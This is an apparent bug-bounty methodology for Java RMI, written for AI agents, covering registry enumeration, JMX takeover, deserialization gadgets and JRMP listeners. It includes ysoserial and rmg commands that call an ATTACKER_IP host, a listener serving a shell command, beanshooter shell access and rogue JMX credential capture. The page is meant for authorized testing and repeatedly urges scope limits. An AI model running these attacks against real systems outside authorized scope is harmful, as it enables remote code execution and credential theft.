---
technology: "Java RMI"
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
family: network-services
evidence: "4 evidence files (see ../internal coverage ledger) — thin unit per standing rule; the evidence supplies registry invocation, JMX takeover, and listener-feeding chains; upstream supplies protocol and tool model"
source: "field-mined engagements + upstream primary sources (OpenJDK JEPs, Oracle CPU advisories, qtc-de tool docs); enriched to the FastAPI methodology standard 2026-12-02"
provenance: "field-mined from 4 engagements (see ../internal coverage ledger) + upstream-verified: Oracle rmiregistry tool reference (1099 default, Naming/LocateRegistry semantics), frohoff/ysoserial README payload table (JRMPClient/JRMPListener presence; Spring bean-factory gadget NOT stock), qtc-de/beanshooter README (enum/standard/tonka/serial/brute/stager usage and output), nmap rmi-vuln-classloader NSE docs, Metasploit auxiliary/gather/java_rmi_registry + related java_rmi_server/java_jmx_server module pages. Accessed 2026-11-12. Wave 4 HT enrichment 2026-11-13: 1b version framing (JEP 320 / JEP 407 removals verified against the OpenJDK JEP pages; port conventions) and 2b remote-method-guesser coverage (actions grounded against the rmg README and the tools-vault rmg note; CVE-2019-2684 verified against NVD — Oracle Java SE RMI, 7u211/8u202/11.0.2/12) rewritten from HackTricks (src/network-services-pentesting/1099-pentesting-java-rmi.md), CC BY-NC 4.0, accessed 2026-11-13. Enrichment 2026-12-02 (to the FastAPI standard): added triage priority table, VULNERABLE/SECURE Java code pairs, noise/scope discipline, verified CVE quick table, coverage closeout, and References. Sources consulted and verified: qtc-de/remote-method-guesser docs/rmg/actions.md (scan-action names, --component reg/dgc, filter-bypass/jep290/localhost-bypass/string-marshalling/useCodebaseOnly/security-manager/activator checks, SSRF support since v4.0.0); Rapid7 vulnerability DB for CVE-2026-21925 (Oracle Java SE, component RMI, CVSS 3.1 4.8 AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:L/A:N, Jan 2026 CPU, affects 8u471/11.0.29/17.0.17/21.0.9/25.0.1); CVE-2026-47065 noted as blog-only/unverified (NVD record unreadable, Oracle advisory 403) and quarantined to the verify-before-you-report note. Accessed 2026-12-02."
last-refresh: 2026-12-02
---

Companion page: [[java-rmi|Java RMI overview]] — what the protocol is and where you will meet it. Tool reference notes live in the separate tools vault; Appendix A names the relevant tools in prose.

# Java RMI Bug Bounty Methodology

**Scope:** the RMI/JRMP serving surface — rmiregistry endpoints (1099 et al.), exported remote objects, JMX connectors (RMI and JMXMP), and Java-serialization delivery over RMI channels. **Out of scope:** HTTP-delivered Java deserialization in web apps (the OFBiz-class lane belongs there), LDAP/JNDI endpoints (ldap unit), the applications exposed THROUGH RMI once invoked.

**Authorization:** presume written permission. Deserialization payloads are code execution by definition — build and detonate only what the engagement scope allows; prefer enumeration + benign invocations (a `String` echo, a canary DNS name) to prove reachability before any gadget. An RMI listener you host is attacker infrastructure: scope it like C2.

## Where the money is (triage priority)

RMI findings cluster by *reachability of a deserialization sink* and *authentication posture*, not by CVE. Work this table top-down on a fresh registry; everything above the line is usually unauthenticated.

| Priority | Class | Typical RMI shape | Typical severity |
|---|---|---|---|
| 1 | JMX no-auth → MBean code deploy | `jmxrmi` connector, empty environment (`authenticate=false`); deploy MLet/TonkaBean → RCE | Critical |
| 2 | Deserialization at an application endpoint | Remote method takes `Object`/`Map`/`List`; args `readObject` on a gadget-rich classpath, no serial filter | Critical |
| 3 | Default-config remote class loading | `useCodebaseOnly=false` + reachable codebase → load attacker classes | Critical |
| 4 | Registry write / rebind hijack | Registry accepts `bind`/`rebind`/`unbind` (locally, or remotely on CVE-2019-2684 JDKs) → other clients `lookup()` your stub | High–Critical |
| 5 | JRMP two-stage against a client-side sink | Target resolves an `rmi://ATTACKER` URL (JNDI/Spring/`JRMPClient`) and deserializes your listener's answer | Critical (in the consuming surface) |
| 6 | Invocable business methods | Hand-written client calls real methods with attacker args (path traversal in `File`, privileged ops the UI hides) | App-specific, often High |
| 7 | Registry / DGC filter bypass | An Trinh gadget beats a registry JEP-290 filter where the runtime is vulnerable | High |
| 8 | SSRF-delivered RMI | An in-app SSRF reaches an internal registry via a gopher/raw payload (rmg `--ssrf`) | High |
| 9 | Unauthenticated enumeration | `list()` + per-stub class/endpoint/ObjID map of internal services | Low–Info (amplifier) |

Phase 1 fingerprints; Phase 2 builds the service map; Phases 3–6 are where the payouts are. Decide which lane you are in *before* generating a single gadget — the JEP-290 posture (from `rmg enum`) tells you whether lanes 2 and 7 are even open.

## Decision tree (one screen)

1. Port speaks JRMP (nmap `java-rmi`/`rmiregistry`, raw handshake) → Phase 1.
2. Registry responds → `list()` bound names → Phase 2 (enumeration) → per-name stub → Phase 3 (invocation).
3. `jmxrmi` in the names / JMX-looking connector → Phase 4 (beanshooter JMX attack).
4. Remote objects deserialize args → Phase 5 (ysoserial delivery) or host listener → Phase 6 (JRMP two-stage).
5. Registry accepts rebind → Phase 3b (client-hijack primitive; report, don't weaponize without sign-off).

## Phase 1 — Fingerprinting

```bash
nmap -sV -p 1090,1098,1099,8980,9002,2222 198.51.100.20     # service: java-rmi / rmiregistry
nmap --script=rmi-vuln-classloader -p 1099 198.51.100.20    # default-config remote class loading → RCE
```

`rmi-vuln-classloader` VULNERABLE output = registry accepts remote codebase class loading (nmap ports 1098/1099/1090/8901-8903). Manual handshake: an RMI endpoint answers a JRMP `JRMI` magic exchange; Metasploit's `auxiliary/gather/java_rmi_registry` enumerates bound names + looks up each remote reference (related scanners: `auxiliary/scanner/misc/java_rmi_server`, `auxiliary/scanner/misc/java_jmx_server`). Do not trust the port number alone.

**Expected output / decision point.** `nmap -sV` printing `java-rmi` or `rmiregistry` on a port confirms JRMP; a raw JRMP endpoint answers the `JRMI`/`0x4a524d49` magic followed by a protocol byte. If nmap shows `ssl/java-rmi` or an *unknown* TLS service on a Java-port, re-probe with a TLS-aware RMI tool (`rmg enum --ssl`) before concluding — a plaintext RMI probe against a TLS listener looks dead. The cheapest confirmation is `rmg enum <host> <port>`: it either prints the bound-name table (→ Phase 2) or fails the handshake (→ not RMI, or TLS/firewalled). Capture: the nmap service line, and the first bytes of the JRMP handshake (`tcpdump`/`ncat` hex) as protocol evidence.

**1b. Version framing that gates the whole hunt.** RMI-IIOP left the platform in Java SE 11 (JEP 320 removed `java.corba` and with it `javax.rmi`/RMI-IIOP support); the Activation system and its `rmid` daemon left in JDK 17 (JEP 407 — the rest of RMI stays). Seeing 1098 or activator-shaped behavior therefore means a legacy runtime or a third-party app server — BOTH remain in scope, but the JDK above the process tells you which of the well-known components can even exist. Port conventions beyond 1099 worth scanning on Java-heavy hosts: 1090, 1199, 4443-4446, 8999-9010, 9999. TLS-wrapped RMI (`ssl/java-rmi` in nmap) is often misidentified — treat any unknown TLS service on those ports as RMI until probed with protocol-aware tooling.

## Phase 2 — Registry enumeration

```java
Registry reg = LocateRegistry.getRegistry("registry.example.com", 9002);
for (String name : reg.list()) System.out.println(name);   // every bound service
Remote stub = reg.lookup("FileService");                   // stub → interface + endpoint port
```

Observed: the registry on 9002 exposed `FileService`; the exploit class did `LocateRegistry.getRegistry(...)`, `registry.lookup("FileService")` — and later `registry.rebind("QuarantineService", stub)` to implant its own service. Enumeration output drives everything: interface names tell you what to implement, stub data reveals the real object port (export ≠ registry port — rescan it).

**2b. remote-method-guesser (`rmg`) — the whole arc in one tool.** Before writing a custom client (Phase 3), run the scanner that wraps registry enumeration, configuration checks, method guessing, and payload delivery:

```bash
rmg enum 198.51.100.20 9010          # one shot: bound names + classes + endpoints + ObjIDs,
                                      # codebase + String-unmarshalling + useCodebaseOnly posture,
                                      # Security Manager + JEP 290 filter status (registry AND DGC),
                                      # registry localhost-bypass probe (CVE-2019-2684),
                                      # registry JEP-290 bypass probe (An Trinh gadget), activator check
rmg guess 198.51.100.20 9010         # brute-force method hashes from bundled wordlists (rmg's own
                                      # + rmiscout's); skips zero-arg methods by default (--zero-arg
                                      # enables; custom lists via --wordlist-file)
rmg call 198.51.100.20 9010 '"id"' --bound-name <name> --signature "String execute(String dummy)"
rmg serial 198.51.100.20 9010 CommonsCollections6 'curl http://ATTACKER_IP:8000/pwned' --component reg
                                      # --component: reg / dgc / act, or a bound name for app objects
rmg objid '[55ff5a5d:17e0501b054:-7ff8, -4004948013687638236]'   # decodes the ObjID; the embedded
                                      # UID timestamp estimates when the object was exported
rmg known javax.management.remote.rmi.RMIServerImpl_Stub          # known-class DB: JMX, methods, vulns
rmg scan 198.51.100.20               # ~100 common RMI ports; prints Registry/Activator/DGC per hit
rmg listen 0.0.0.0 4444 CommonsCollections6 '<cmd>'               # JRMPListener wrapper (Phase 6)
rmg roguejmx 0.0.0.0 4444            # rogue JMX listener to capture JMX credentials
```

The three checks that change your plan: **`enum`'s CVE-2019-2684 probe** (Oracle Java SE RMI bug, 7u211/8u202/11.0.2/12 era — the registry's localhost restriction is bypassable, so REMOTE `bind`/`unbind`/`rebind` become possible; treat the rebind-hijack primitive of Phase 3 as remotely reachable on vulnerable JDKs); **the registry JEP-290 bypass probe** (the An Trinh gadget class bypasses registry deserialization filters where the runtime is vulnerable — `serial` against `reg` then beats a "JEP 290 installed" verdict); and **`guess`** — RMI has no remote reflection, but method-hash brute force from wordlists recovers callable signatures (`String execute(String)`, `void logMessage(int, String)`) that Phase 3's hand-written client would otherwise need client jars for. Tool labels are hypotheses from response behavior — verify against the exact runtime before reporting. Alternatives: rmiscout (BishopFox; method guessing with its own wordlist), BaRMIe (older enumeration + deserialization checks).

**Reading `rmg enum` output (the eight sub-checks, each a `--scan-action`).** The single enum pass is your whole posture map — read each line as a go/no-go for a later phase:

| enum sub-check (`--scan-action`) | VULNERABLE / Non-Default verdict means | Routes you to |
|---|---|---|
| `list` | bound names + class behind each, ObjID, endpoint, TLS | Phase 2/3 target list |
| `codebase` | server exposes a remote codebase (HTTP/file) | codebase RCE candidate |
| `string-marshalling` | "Outdated" = String read via `readObject` (not `readString`) | registry-side deser reachable; `filter-bypass` may work remotely |
| `useCodebaseOnly` (registry only) | "Non Default" = `useCodebaseOnly=false` | remote class loading lane (priority 3) |
| `localhost-bypass` | "Vulnerable" = CVE-2019-2684 | remote `bind`/`rebind`/`unbind` → Phase 3b |
| `security-manager` | legacy/absent SecurityManager on DGC path | widens class-loading options |
| `jep290` | "Vulnerable" = a `HashMap` to the DGC deserialized | registry/DGC deser unfiltered → Phase 5 |
| `filter-bypass` | "Vulnerable" = An Trinh gadget accepted | priority-7 filter bypass → `serial --component reg` |
| `activator` | "Vulnerable" = an Activator is present | legacy codebase attacks (pre-JDK-17) |

Decision point: a `jep290: Non Vulnerable` + `useCodebaseOnly: Current Default` registry is hardened at the *registry* — pivot to application-object endpoints (lane 2) and JMX (lane 1), which are frequently still unfiltered, rather than burning time on registry gadgets. **Note on `guess` at volume:** method-hash brute force sends one invalid-typed call per candidate and does *not* execute the method — EXCEPT zero-arg methods, which rmg skips by default precisely because `--zero-arg` would actually invoke them server-side. Leave `--zero-arg` off unless the scope permits side effects. Capture: the full `enum` block verbatim (it is the posture evidence), and the recovered signature list from `guess`.

**SSRF-delivered RMI (rmg `--ssrf`, since v4.0.0).** When you cannot reach the registry directly but the target app has an SSRF primitive, rmg can emit the RMI exchange as an SSRF payload instead of contacting the service: `--ssrf` generates the payload, `--gopher`/`--encode` wrap it for a gopher sink, and `--ssrf-response <hex>` parses the captured RMI answer back into readable enum output. This turns an in-app SSRF into blind registry enumeration/invocation. Report it as a chain (SSRF + internal RMI), and keep the volume to the single request the PoC needs.

## Phase 3 — Remote object invocation (write the client)

When the service is a custom application object (no JMX):

1. Recover the remote interface: decompile client jars shipped with the product, or infer from server-side source once readable (observed: an exploit class implemented the `FileService` interface and invoked its methods directly — method `rebind(QuarantineConfiguration)` with `new File("/dev/shm/leak/")` args, i.e. real business methods with attacker-chosen parameters).
2. `javac` a client against the interface, `lookup()` the stub, invoke methods: benign first (`toString`-class), then the business methods with your data (path traversal in `File` args, privilege functions the UI never exposed).
3. Argument types matter: parameters are serialized to the server — anything passing through a `readObject` is Phase 5 territory.

Registry write primitive: `rebind(name, yourStub)` succeeds when the registry accepts it (observed in the field) — that is a client-hijack finding (other clients will `lookup()` YOUR object); report it, and weaponize only with explicit scope.

**3b. Rebind-hijack evidence (state-changing — gate it).** `bind`/`rebind`/`unbind` mutate the registry other clients depend on; `unbind` of a live name is a denial of service. Do the minimum that proves the primitive: `bind` a NEW, obviously-yours name (`pentest-canary-<id>`) pointing at a benign stub, show `list()` now contains it, then `unbind` your own canary to clean up. Never overwrite or remove a production name without written sign-off. Capture: the pre-state `list()`, the successful bind response, the post-state `list()`, and your cleanup `unbind`. On a CVE-2019-2684 runtime (`localhost-bypass: Vulnerable`), state this is reachable *remotely*, not just from localhost — that is the severity multiplier.

**3c. Code pair — the deserialization sink on an exported object.** The code-level failure mode behind lanes 2 and 7: a remote method whose argument is `Serializable` (any `Object`, `Map`, `List`, or custom bean) deserializes attacker bytes inside the server JVM, on whatever the server's classpath holds.

```java
// VULNERABLE — Serializable argument, no serialization filter on the exported object.
// opts arrives as raw bytes and is readObject'd before your code runs;
// a gadget on the classpath (commons-collections, etc.) executes during deserialization.
public interface ReportService extends Remote {
    String generate(Map<String, Object> opts) throws RemoteException;
}
UnicastRemoteObject.exportObject(impl, 0);   // default export: inherits only the JVM-wide filter, if any

// SECURE — (a) do not accept open-ended Serializable types, and
//          (b) install a strict allowlist filter so unexpected classes are rejected pre-construction.
ObjectInputFilter allow = ObjectInputFilter.Config.createFilter(
    "com.example.dto.*;java.lang.*;java.util.*;!*");   // explicit allowlist, deny-all tail
// JDK 9+ export overload accepts a per-object filter; or set JVM-wide and RMI-specific filters:
//   -Djdk.serialFilter=com.example.dto.*;!*
//   -Dsun.rmi.registry.registryFilter=...      (registry)
//   -Dsun.rmi.transport.dgcFilter=...          (DGC — keep the restrictive built-in default)
```

Test it without detonating: deliver the `URLDNS` probe (DNS lookup only, no code exec) as the serialized argument and watch your canary nameserver. A DNS hit proves the sink deserializes; only then, with scope, escalate to a classpath-matched gadget. A rejected class (serial filter) returns an `InvalidClassException`-shaped error — that is the SECURE signal, and it belongs in your report as "filtered at this endpoint."

## Phase 4 — JMX attacks (beanshooter)

JMX connector `jmxrmi` (or JMXMP) without authentication:

```bash
java -jar beanshooter.jar enum 198.51.100.20 1090            # auth? SASL profile? non-default MBeans? tomcat users?
java -jar beanshooter.jar standard 198.51.100.20 1090 tonka  # deploy via StandardMBean (no outbound needed)
java -jar beanshooter.jar tonka shell 198.51.100.20 1090     # command shell through the TonkaBean
```

Observed: `2222/tcp open java-rmi`; enum showed `jmxrmi` "does not require authentication"; standard+tonka produced a shell. beanshooter's `enum` also lists MBeans and Tomcat users; `serial` performs ysoserial-backed deserialization (pre/post-auth); `brute` covers SASL credentials; `stager` serves MBeans over HTTP for MLet deployment. Tomcat variant (observed): the manager's text/JMX interfaces are HTTP-exposed JMX documented as "intended for tools" and CSRF-exempt — treat their URLs as an RMI-alternative delivery lane.

**Decision point / expected output.** `beanshooter enum` either prints "requires authentication" (→ `brute` for SASL creds, or pivot) or "does not require authentication" (→ `standard`/`tonka`, straight to a shell). The no-auth verdict IS the finding — the root cause is a JVM started without the authenticator, and you can usually confirm it from `ps`:

```java
// VULNERABLE — connector server built with an empty environment: no authenticator, no TLS.
JMXConnectorServer cs = JMXConnectorServerFactory.newJMXConnectorServer(
    new JMXServiceURL("service:jmx:rmi:///jndi/rmi://0.0.0.0:1090/jmxrmi"),
    null,                                          // null env == authenticate=false, ssl=false
    ManagementFactory.getPlatformMBeanServer());
// equivalently at launch:
//   -Dcom.sun.management.jmxremote.authenticate=false
//   -Dcom.sun.management.jmxremote.ssl=false

// SECURE — authenticator + TLS + a deserialization allowlist on the RMI connection.
Map<String, Object> env = new HashMap<>();
env.put("jmx.remote.authenticator", new MyJMXAuthenticator());   // or password+access files
env.put("com.sun.management.jmxremote.ssl", "true");
env.put("jmx.remote.rmi.server.credential.types",                // allowlist deser of login creds
        new String[] {"java.lang.String", "[Ljava.lang.String;"});
```

Evidence for (c) in the disclosure list: name the missing `com.sun.management.jmxremote.authenticate` flag, capture the `enum` "does not require authentication" line, and — before any shell — list a benign MBean attribute (`java.lang:type=Runtime` `VmName`) to prove read access. Escalate to `tonka shell` only with explicit RCE sign-off; one `id`/`hostname` is sufficient proof.

## Phase 5 — Deserialization via RMI (ysoserial)

Method arguments deserialize server-side; deliver a gadget:

```bash
java -jar ysoserial.jar CommonsBeanutils1 'curl http://ATTACKER_IP/dns-canary' > payload.bin
# feed payload.bin as the serialized argument to any invoked method (or registry operation)
```

Gadget choice = target classpath, not target CVE: CommonsCollections* need commons-collections on the server; Spring gadgets need Spring. JEP 290 filters on modern JDKs block many first-stage gadgets at the registry — try application-object endpoints (they often run unfiltered) and downgrade claims accordingly. URLDNS is the safe probe (DNS-only, no code exec) for "does it deserialize at all".

**Probe-first sequence (the only safe ordering).**

```bash
# 1. Prove deserialization with a DNS-only canary — no code runs on the target.
java -jar ysoserial.jar URLDNS 'http://CANARY.dns.example.com' > probe.bin
#    deliver probe.bin to the sink; a lookup for CANARY.dns.example.com at your authoritative NS = sink confirmed
# 2. Only if (1) hits AND scope allows RCE: pick a gadget your recon says is on the classpath.
java -jar ysoserial.jar CommonsCollections6 'curl http://ATTACKER_IP:8000/pwned' > payload.bin
```

Decision point: a URLDNS hit with a *classpath* gadget failing usually means the gadget library is absent, not that the sink is safe — re-run recon on the server's jars before downgrading. A URLDNS miss at the registry but a hit at an application endpoint is the common modern split (JEP-290 filters the registry/DGC, the app object runs open) — report it precisely. Capture: the DNS query log (timestamp + querying resolver), the exact gadget class, and the classpath evidence (jar listing, dependency manifest, or the error that revealed the library). The `rmg serial --component reg|dgc|<bound-name>` form delivers the same gadgets through rmg when you want its JEP-290-aware error reporting instead of raw ysoserial.

## Phase 6 — Attacker-side JRMP listener (two-stage)

Make the TARGET connect to YOU and deserialize what you serve:

```bash
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 1099 CommonsCollections6 'bash -c /tmp/shell.sh'
java -jar ysoserial.jar JRMPClient 'ATTACKER_IP:1099' > connect-back.bin   # delivered via Phase 5 sink
```

Observed: docker-built ysoserial ran the JRMP listener on 1099; the target was fed a gadget causing an outbound `rmi://ATTACKER_IP/test` fetch (Spring bean-factory `<shareable-resource>` XML injection), and the listener answered with the second-stage payload. Note provenance: that Spring bean-factory gadget came from an extended build — stock ysoserial's payload list does not include it; verify your jar actually contains a gadget before betting a delivery window on it.

**Precondition / evidence.** Phase 6 only applies when the TARGET can be made to connect outward — a JNDI/`rmi://` lookup, a Spring `JRMPClient`-style sink, or any code that resolves an attacker URL. The listener is attacker infrastructure: bind it to scoped infrastructure only, log every connection, and tear it down after the PoC. Capture: the inbound connection from the target IP (your listener log or `tcpdump`), the gadget served, and the resulting effect (a canary callback is enough). This finding belongs to the *consuming* surface (the app that resolved your URL), so cross-reference it there — the RMI listener is the mechanism, not the vulnerable component.

## Noise and scope discipline (what NOT to do at volume)

RMI tooling is loud and several actions are irreversibly state-changing. Keep every probe single-request and reversible unless scope says otherwise.

- **Gadgets are RCE, full stop.** Default to the `URLDNS` canary; generate a classpath gadget only after the canary confirms the sink and the engagement authorizes code execution. One benign proof (`id`, a DNS hit) closes the finding — do not loop a shell.
- **Registry mutation is not a probe.** `rebind`/`unbind` change state other clients see; `unbind` of a live name is a DoS. Bind only your own canary name, verify, and `unbind` your own canary. Never touch a production name without written sign-off.
- **`guess` can execute methods.** Method-hash brute force is safe for non-zero-arg signatures (invalid-typed, never invoked); `--zero-arg` actually calls them. Leave it off unless side effects are permitted.
- **`rmg scan` sweeps ~100 ports.** Treat it like any port sweep against the scope's rate rules — one pass, not a loop.
- **No parser/memory floods.** Do not fuzz the JRMP parser or fire parallel gadget streams to force OOM; a single crafted request that demonstrates the sink is the evidence.
- **Listeners and rogue JMX capture are C2-class.** `rmg listen`/`roguejmx` and `JRMPListener` collect connections and credentials — scope the host, log it, and dismantle it when done.
- **Don't exfiltrate.** Read the one attribute or file the proof needs; never pull data beyond the PoC, and clean up any canary bindings/accounts.

## Verified CVE quick table

Weighted to the current-year advisory; older entries are one-line context only (the techniques above, not these IDs, are the product). Verify the exact runtime before attaching any CVE to a report.

| Component | CVE | Problem | Fixed / note |
|---|---|---|---|
| Oracle Java SE — **RMI** | **CVE-2026-21925** | Current-year. Unauthenticated, network-reachable, *difficult* to exploit (CVSS 3.1 **4.8**, `AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:L/A:N`); limited read + update/insert/delete of a *subset* of data. Not RCE — a hardening/data-integrity data point, not a shell. | Jan 2026 CPU; affects 8u471, 11.0.29, 17.0.17, 21.0.9, 25.0.1 (+ GraalVM) |
| Oracle Java SE — RMI registry | CVE-2019-2684 | Registry localhost restriction bypassable → remote `bind`/`unbind`/`rebind` (the Phase 3b primitive becomes *remote*). `rmg enum`'s `localhost-bypass` probe detects it. | 7u211 / 8u202 / 11.0.2 / 12 |
| JDK serialization (JEP 290 era) | — | Registry/DGC deserialization filters; "An Trinh" gadget bypasses the registry filter on vulnerable runtimes (`rmg enum` `filter-bypass`). Oracle treats the registry bypass as defense-in-depth, patched on current endpoints. | JEP 290 filters: JDK 9+ (backported 8u121/7u131) |
| Historical deser (context, one line) | CVE-2015-4852 & kin | The commons-collections-over-RMI/T3 era that made RMI a deserialization lane; relevant only as classpath-gadget background. | long patched |

**Verify before you report — an unconfirmed claim in circulation.** A 2026 blog describes **CVE-2026-47065** as a CVSS-9.8 `ObjectInputFilter`/JEP-290 bypass via the proxy-class descriptor path (`TC_PROXYCLASSDESC` → `readProxyDesc`/`resolveProxyClass`, which it claims escapes the filter's class checks), naming RMI and JMX as high-risk surfaces. As of 2026-12-02 this is **blog-only**: the NVD record was not readable and no Oracle/OpenJDK primary source confirmed the ID, mechanism, affected versions, or a fix. If a registry/DGC *with* a serial filter still accepts a proxy-based gadget, that is worth investigating as technique — but do not cite this CVE or its 9.8 score until a primary advisory exists. A target-side JDK-core filter-bypass is an extraordinary claim; demand the advisory link.

## Coverage closeout — falsifiable claims

Know when you are done, and be able to defend it. Frame coverage as claims you actively tried to *disprove*: a claim you attacked hard and could not break is evidence; a checklist you ticked is not. Record the method, the payload, the result — and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The port speaks JRMP / RMI at all | TLS- and plaintext-aware probes (`rmg enum`, `rmg enum --ssl`) both fail the handshake |
| An unauthenticated client can map the services | `list()`/`rmg enum` returns no bound names, or the registry refuses the connection |
| A bound object deserializes attacker bytes | the `URLDNS` canary never resolves at any endpoint (registry, DGC, every bound name) |
| The registry/DGC filter is bypassable | `rmg enum` reports `jep290: Non Vulnerable` *and* `filter-bypass: Non Vulnerable` |
| The registry accepts a remote write (hijack) | `bind` of a canary is refused, and `localhost-bypass: Non Vulnerable` (CVE-2019-2684 absent) |
| The registry loads remote classes | `useCodebaseOnly: Current Default` and no reachable codebase is advertised |
| A JMX connector is reachable without auth | `beanshooter enum` reports authentication required on every JMX port found |
| A recovered business method reaches an unsafe sink | no guessed/known signature moves state or touches a file/OS/URL with attacker args |
| The target can be made to connect to my listener | no sink resolves an attacker `rmi://`/JNDI URL (Phase 6 has no entry point) |

Two claims you usually cannot close from outside: whether JRMP crosses an internal segment in cleartext (name it as a deployment requirement, confirmable only with authorized on-segment capture), and the *complete* method set of a custom object (method guessing is wordlist-bounded — state the wordlist and that absence of a hit is not absence of a method).

## Disclosure notes

- Separate findings: (a) unauthenticated registry enumeration (info), (b) invocable business methods (app-specific impact), (c) JMX no-auth (RCE-equivalent, name the missing `com.sun.management.jmxremote.authenticate`), (d) successful gadget RCE (state gadget + classpath evidence).
- Name JVM flags in evidence where visible (`ps` output): `useCodebaseOnly=false`-class configurations and `authenticate=false` are config findings even before exploitation.
- Deserialization reports must state the JEP-290 posture honestly: "blocked at registry, accepted at application endpoint" is a different severity than blanket RCE.

## Appendix A — Tool mapping (prose)

- **nmap** (`-sV`, `rmi-vuln-classloader` NSE) — JRMP service detection and the classloader RCE check.
- **Metasploit** — `auxiliary/gather/java_rmi_registry` (bound-name enumeration), `auxiliary/scanner/misc/java_rmi_server`, `auxiliary/scanner/misc/java_jmx_server`, `exploit/multi/misc/java_rmi_server`.
- **ysoserial** — gadget generation (`CommonsBeanutils1`, `CommonsCollections6`, `URLDNS` probe, `JRMPClient`) and `ysoserial.exploit.JRMPListener` two-stage listener.
- **beanshooter** — JMX enumeration and takeover: `enum`, `standard`, `tonka shell`, `serial`, `brute`, `stager` (MBean ops: tonka, mlet, tomcat, hotspot, diagnostic, recorder).
- **remote-method-guesser (`rmg`)** — the RMI generalist (Phase 2b): `enum` (eight `--scan-action` checks), `guess`, `call`, `codebase`, `serial --component`, `objid`, `known`, `scan`, `listen`, `roguejmx`, plus `--ssrf`/`--gopher`/`--ssrf-response` for SSRF-delivered RMI (v4.0.0+); rmiscout (BishopFox) and BaRMIe are the alternatives for method guessing and legacy checks.
- **javac / a Java IDE** — writing the custom client (Phase 3) against recovered remote interfaces.
- **Burp Suite** — for the HTTP-fronted JMX/text-interface variant (Tomcat manager lanes).
- **tcpdump / Wireshark** — JRMP traffic dissection when reconstructing method signatures from captures.

## References

Primary and tool sources consulted for this methodology; verify the exact runtime behavior against the current tool/advisory before relying on any single line.

- remote-method-guesser — actions reference (enum sub-checks, `--component`, `--ssrf`, `guess` semantics) — https://github.com/qtc-de/remote-method-guesser/blob/master/docs/rmg/actions.md
- remote-method-guesser — project README — https://github.com/qtc-de/remote-method-guesser
- beanshooter (JMX enumeration/takeover) — https://github.com/qtc-de/beanshooter
- rmiscout (BishopFox; method guessing) — https://github.com/BishopFox/rmiscout
- ysoserial (gadgets, `JRMPClient`/`JRMPListener`) — https://github.com/frohoff/ysoserial
- nmap NSE `rmi-vuln-classloader` — https://nmap.org/nsedoc/scripts/rmi-vuln-classloader.html
- Oracle rmiregistry tool reference (default 1099, Naming/LocateRegistry) — https://docs.oracle.com/en/java/javase/21/docs/specs/man/rmiregistry.html
- JEP 290: Filter Incoming Serialization Data — https://openjdk.org/jeps/290
- JEP 320: Remove the Java EE and CORBA Modules (removes `java.corba`/RMI-IIOP in Java SE 11) — https://openjdk.org/jeps/320
- JEP 407: Remove RMI Activation (JDK 17) — https://openjdk.org/jeps/407
- CVE-2026-21925 (Oracle Java SE, component RMI; CVSS 4.8) — Rapid7 vulnerability DB — https://www.rapid7.com/db/vulnerabilities/cve-2026-21925/
- Oracle Critical Patch Update Advisory, January 2026 (authoritative source for CVE-2026-21925 fix versions) — https://www.oracle.com/security-alerts/cpujan2026.html
- CVE-2019-2684 (RMI registry localhost bypass) — https://nvd.nist.gov/vuln/detail/CVE-2019-2684
- An Trinh, "Far Sides of Java Remote Protocols" (Black Hat EU 2019; registry filter bypass, localhost bypass) — https://i.blackhat.com/eu-19/Wednesday/eu-19-An-Far-Sides-Of-Java-Remote-Protocols.pdf
- CVE-2026-47065 — **unverified/blog-only** (proxy-class `ObjectInputFilter` bypass claim; no primary advisory confirmed as of 2026-12-02) — https://labs.cosmicbytez.ca/security/cve-2026-47065
